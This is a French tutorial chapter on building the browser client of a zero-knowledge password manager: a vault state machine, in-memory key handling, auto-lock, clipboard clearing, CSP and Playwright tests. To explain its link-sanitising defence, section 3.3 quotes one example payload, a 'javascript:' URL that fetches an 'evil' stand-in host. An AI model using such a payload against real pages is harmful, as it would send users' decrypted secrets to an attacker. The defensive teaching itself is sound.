# Cours 03 : l'interface client

> Fichiers : `src/components/*`, `src/lib/client/*`, `src/app/globals.css`, `src/app/page.tsx` · refactor de `src/lib/crypto/vault-keys.ts`
> Vérifié dans un vrai Chrome (Playwright) contre un vrai PostgreSQL : 13 scénarios OK, aucune violation CSP

![Bureau](../screenshots/desktop.png)

Les cours 01 et 02 ont construit la crypto et un serveur aveugle. Ici, on construit la seule partie du système qui voit tes secrets en clair : **l'onglet de ton navigateur**. Toute la conception vise à réduire au strict minimum *où* et *combien de temps* ce clair existe.

---

## 1. Une machine à états explicite (`lib/client/useVault.ts`)

```
loading ──▶ signedOut ──login / register──▶ unlocked
   │                                          │  ▲
   └──────────────▶ locked ◀──────lock────────┘  │
                      └──────────unlock──────────┘
```

| État | Cookie de session | Clé de vault en mémoire | Clair en mémoire |
|---|---|---|---|
| `signedOut` | non | non | non |
| `locked` | **oui** | non | non |
| `unlocked` | oui | **oui** | **oui** |

La distinction **verrouillé / déconnecté** est fondamentale, c'est la même que chez Bitwarden :
- *verrouiller* oublie la clé mais garde la session. Rouvrir exige le mot de passe maître, mais aucun aller-retour d'authentification ;
- *se déconnecter* détruit aussi la session côté serveur.

Pourquoi une machine à états plutôt que des booléens `isLoggedIn`, `isUnlocked` ? Avec deux booléens, on a 4 combinaisons, dont une absurde (déverrouillé mais pas connecté). Un type union `"loading" | "signedOut" | "locked" | "unlocked"` rend **les états impossibles impossibles à représenter**, et TypeScript vérifie que chaque écran traite chaque cas.

### 1.1 Où vit la clé ?

Dans un `useRef`, uniquement en mémoire de l'onglet. **Jamais** dans `localStorage`, `sessionStorage` ou IndexedDB : ces stockages sont lisibles par tout script de la page et persistent sur le disque. Conséquences voulues, toutes vérifiées par le test navigateur :
- recharger la page = vault verrouillé ;
- fermer l'onglet = clé détruite ;
- un test inspecte `localStorage`, `sessionStorage` et `document.cookie` et vérifie qu'on n'y trouve ni secret ni cookie de session (`HttpOnly` le rend invisible au JS).

Et c'est une `CryptoKey` **non extractable** (cours 01, §2.3) : même un script injecté ne pourrait pas en lire les octets.

Pourquoi `useRef` et pas `useState` pour la clé ? Elle ne s'affiche jamais, donc la changer ne doit pas provoquer de re-rendu. Et un `ref` ne passe pas par les outils de debug React qui sérialisent l'état.

### 1.2 Un seul Argon2id par connexion (refactor de `vault-keys.ts`)

Le premier `unlock()` du cours 01 dérivait les clés depuis le mot de passe. Pour le login, il fallait l'authKey **avant** d'appeler le serveur, puis déballer la clé de vault **après** sa réponse. Avec l'ancien découpage, on aurait calculé Argon2id deux fois (~0,5 s chacune sur mobile).

J'ai donc découpé en deux fonctions composables :
- `deriveAccountKeys(password, salt, params)` → `{ authKey, encKey }` (le seul Argon2id) ;
- `unwrapVaultKey(encKey, wrapped)` → clé de vault.

`unlock()` est réécrite par-dessus ces deux fonctions. Les 16 tests du cours 01 passent toujours : c'est l'intérêt d'avoir écrit les tests *avant* le refactor.

### 1.3 Laisser respirer l'interface pendant Argon2id

Argon2id en WebAssembly bloque le thread principal ~0,5 s. Si on le lance directement dans le gestionnaire du clic, React n'a pas le temps d'afficher « Dérivation de la clé… » : l'écran semble figé. `await nextFrame()` (un `setTimeout` de 30 ms) rend la main au navigateur pour qu'il peigne le bouton désactivé, puis le calcul démarre.

La solution « propre » serait un **Web Worker** (Argon2 sur un autre thread). On le fera si la durée devient gênante. À 480 ms mesurés, c'est un compromis acceptable pour l'instant.

---

## 2. Synchronisation et concurrence

- **Au déverrouillage** : synchro complète, tout est déchiffré d'un coup. `Promise.all` déchiffre les entrées en parallèle, AES-GCM étant matériellement accéléré (instructions AES-NI) ;
- **Au retour sur l'onglet** (`focus`) : synchro incrémentale `?since=serverTime`. Tu modifies un mot de passe sur ton téléphone, tu reviens sur ton PC, il est à jour ;
- **Conflit 409** : le verrou optimiste du cours 02 renvoie `revision_conflict`. Le client recharge alors tout et affiche « modifiée sur un autre appareil, refais ta modification ». On ne fusionne jamais automatiquement deux versions d'un secret : c'est à toi de trancher ;
- **401 en cours d'usage** (session expirée après 12 h) : le wrapper `guard()` verrouille et renvoie à l'écran de connexion.

L'id d'une nouvelle entrée est créé par `crypto.randomUUID()` **avant** le chiffrement, parce qu'il sert d'AAD (cours 01, §3.2).

---

## 3. Défenses spécifiques à l'interface

### 3.1 Verrouillage automatique (`useAutoLock.ts`)

- **5 min d'inactivité** (aucun clic, touche, scroll ou toucher) → verrouillage ;
- **onglet caché plus de 60 s** (téléphone en veille, changement d'app) → verrouillage au retour.

Menace couverte : l'appareil laissé ouvert. C'est le scénario d'attaque le plus courant dans la vraie vie, bien plus fréquent qu'une cryptanalyse.

Détail d'implémentation : `lockRef.current = lock` à chaque rendu. L'effet ne se ré-abonne pas aux événements à chaque rendu, mais appelle toujours la dernière version de `lock`. C'est le pattern **« latest ref »**, qui évite les fermetures (*closures*) périmées.

### 3.2 Presse-papier éphémère (`clipboard.ts`)

Le presse-papier est partagé avec **toutes** les applications. Sur iOS, macOS et Windows, il est souvent **synchronisé entre appareils**. On l'efface donc 30 s après une copie, mais seulement s'il contient encore notre secret : si tu as copié autre chose entre-temps, on n'y touche pas.

### 3.3 Liens sûrs (`ItemDetail.tsx → safeHref`)

Une URL stockée comme `javascript:fetch('https://evil/?'+…)` deviendrait, une fois affichée en lien et cliquée, une exécution de code dans la page qui contient ton vault déchiffré. On n'affiche un lien cliquable que pour `http:` et `https:`. Les liens externes portent aussi `rel="noopener noreferrer"` : la page ouverte ne peut pas manipuler la nôtre via `window.opener` (*reverse tabnabbing*), et ne reçoit pas notre URL.

React échappe automatiquement tout texte affiché. On n'utilise **jamais** `dangerouslySetInnerHTML`. Une note contenant `<script>` s'affiche comme du texte.

### 3.4 Aucun style inline

Notre CSP (`style-src 'self' 'nonce-…'`) bloque les attributs `style="…"` rendus côté serveur. Tout le style est donc dans `globals.css`. C'est une contrainte, mais aussi une protection : l'injection CSS permet d'exfiltrer des données (sélecteurs d'attributs + images de fond). Le test navigateur confirme qu'il n'y a **aucune violation CSP** dans la console.

### 3.5 Les attributs `autocomplete`

- `username` / `current-password` sur le login : le gestionnaire du navigateur peut proposer ton email ;
- `new-password` sur le mot de passe d'une entrée : le navigateur ne pré-remplit pas le champ avec un mot de passe enregistré ailleurs ;
- `off` sur l'identifiant d'une entrée.

### 3.6 L'écran de création

- Au moins 12 caractères et une confirmation obligatoire (une faute de frappe à la création = vault perdu à jamais) ;
- Un avertissement explicite : **ce mot de passe ne peut pas être réinitialisé**. C'est la contrepartie directe du zero-knowledge. Si quelqu'un pouvait te le réinitialiser, il pourrait aussi lire ton vault.

---

## 4. Le générateur dans l'interface

Il réutilise `generatePassword` (rejet + Fisher-Yates, cours 01 §6) et affiche l'**entropie** en temps réel : longueur × log₂(alphabet). Repères :
- < 50 bits : faible, cassable hors ligne ;
- 70 bits : bonne, pour un site qui hache correctement ;
- ≥ 100 bits : excellente, hors de portée de tout bruteforce.

Par défaut : 20 caractères, toutes familles, soit ~126 bits.

---

## 5. Responsive : un seul code, deux mises en page

| | Bureau (> 800 px) | Mobile |
|---|---|---|
| Disposition | grille 2 colonnes : liste + détail | une colonne : la liste **ou** le détail |
| Navigation | clic sur la liste | bouton « ← Retour » |

C'est fait en CSS pur (`@media` + classe `panel-open`), sans dupliquer de composants. `100dvh` (*dynamic viewport height*) s'adapte à la barre d'adresse mobile qui apparaît et disparaît. `env(safe-area-inset-*)` évite l'encoche de l'iPhone. C'est la base de la PWA de l'étape suivante.

| Liste mobile | Détail mobile |
|---|---|
| ![](../screenshots/mobile-liste.png) | ![](../screenshots/mobile-detail.png) |

---

## 6. Comment ça a été vérifié

Un script Playwright a piloté un vrai Chrome contre l'app compilée en production (`next build && next start`), branchée sur un vrai PostgreSQL :

1. refus d'un mot de passe maître trop court
2. création du vault (Argon2id 64 Mio : **480 ms**)
3. ajout avec mot de passe généré
4. recherche locale
5. copie dans le presse-papier, contenu vérifié
6. modification
7. verrouillage, puis refus d'un mauvais mot de passe
8. déverrouillage
9. rechargement de la page → verrouillé
10. aucun secret dans le stockage du navigateur
11. déconnexion, puis reconnexion complète depuis zéro
12. suppression avec confirmation
13. parcours mobile (390 × 844)

**Prochaine étape** : PWA installable sur ton téléphone, 2FA TOTP sur la connexion, CI GitHub Actions, puis le déploiement Vercel avec la base Neon.
